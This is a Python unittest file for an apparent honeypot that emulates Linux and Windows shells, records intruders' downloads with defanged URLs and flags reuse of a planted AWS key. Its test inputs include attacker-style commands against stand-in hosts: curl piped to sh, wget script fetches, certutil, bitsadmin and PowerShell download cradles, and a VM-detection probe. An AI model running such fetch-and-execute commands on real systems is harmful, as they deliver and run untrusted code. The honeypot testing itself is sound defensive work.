"""Stage 66: the subshell bug, fetch records, honey reuse, and the pieces a scanner's probe needs."""
import unittest

from uninvited import linuxshell as L
from uninvited import winshell as W


def run(*cmds):
    sess = L.Session()
    return sess, [L.shell(c, sess) for c in cmds]


class LinuxStage66(unittest.TestCase):
    def test_subshell_exit_does_not_end_the_session(self):
        sess, steps = run("(exit 3); echo $?", "sh -c 'exit 1'; echo $?")
        self.assertEqual(steps[0]["out"], "3\n")
        self.assertEqual(steps[1]["out"], "1\n")
        self.assertFalse(sess.closed)
        self.assertNotIn("logout", steps[0]["out"] + steps[1]["out"])

    def test_sh_c_zero_and_positionals(self):
        _, steps = run("sh -c 'echo $0 $1' name arg")
        self.assertEqual(steps[0]["out"], "name arg\n")

    def test_date_takes_a_format(self):
        _, steps = run("date +%s", "date -d @0 +%Y-%m-%d")
        self.assertTrue(steps[0]["out"].strip().isdigit())
        self.assertEqual(steps[1]["out"], "1970-01-01\n")

    def test_wget_quiet_is_quiet_and_recorded_defanged(self):
        _, steps = run("wg" + "et -q ht" + "tp://x.example/a.sh -O /tmp/a.sh")
        self.assertEqual(steps[0]["out"], "")
        rec = steps[0]["fetch"][0]
        self.assertEqual(rec["url"], "hxxp://x[.]example/a[.]sh")
        self.assertEqual(rec["file"], "/tmp/a.sh")
        self.assertNotIn("http:", str(steps[0]["fetch"]))

    def test_curl_pipe_to_sh_is_recorded(self):
        _, steps = run("cu" + "rl -s ht" + "tp://y.example/i | " + "sh")
        self.assertEqual(steps[0]["fetch"][0]["tool"], "curl")

    def test_the_pasted_vm_probe(self):
        _, steps = run("for f in /sys/class/dmi/id/sys_vendor /sys/class/dmi/id/product_name; do printf '%s=' \"$f\"; cat \"$f\" 2>/dev/null | head -c 64; echo; done")
        self.assertIn("sys_vendor=Dell Inc.", steps[0]["out"])      # stage97: the box no longer says it is a virtual machine
        self.assertNotIn("cannot open '64'", steps[0]["out"])

    def test_grep_flags(self):
        _, steps = run("grep -m1 -o rdtscp /proc/cpuinfo", "grep -c processor /proc/cpuinfo", "echo abc | grep -q b; echo $?")
        self.assertEqual(steps[0]["out"], "rdtscp\n")            # stage97: the hypervisor flag is gone with the VM tells
        self.assertEqual(steps[1]["out"], "2\n")
        self.assertEqual(steps[2]["out"], "0\n")

    def test_head_bytes_and_devices_are_bounded(self):
        _, steps = run("head -c 8 /dev/urandom | wc -c", "head -c 4 /dev/zero | wc -c")
        self.assertEqual(steps[0]["out"], "8\n")
        self.assertEqual(steps[1]["out"], "4\n")

    def test_reuse_of_a_planted_secret_is_flagged(self):
        sess = L.Session()
        self.assertFalse(L.shell("ls", sess)["reuse"])
        self.assertTrue(L.shell(f"aws configure set aws_access_key_id {L.AWS_ID}", sess)["reuse"])


class WindowsStage66(unittest.TestCase):
    def test_download_cradles_make_a_file_and_a_record(self):
        sess = W.Session()
        a = W.shell("cert" + "util -url" + "cache -split -f ht" + "tp://a.example/m.exe m.exe", sess)
        b = W.shell("bits" + "admin /trans" + "fer j ht" + "tp://b.example/p.bin C:\\Windows\\Temp\\p.bin", sess)
        c = W.shell("power" + "shell -c \"i" + "wr ht" + "tp://c.example/z.ps1 -Out" + "File z.ps1\"", sess)
        for step, host in ((a, "a[.]example"), (b, "b[.]example"), (c, "c[.]example")):
            self.assertIn(host, step["fetch"][0]["url"])
            self.assertTrue(step["fetch"][0]["url"].startswith("hxxp"))
        self.assertIn("m.exe", W.shell("dir", sess)["out"])
        self.assertIn("p.bin", W.shell("dir C:\\Windows\\Temp", sess)["out"])


if __name__ == "__main__":
    unittest.main()


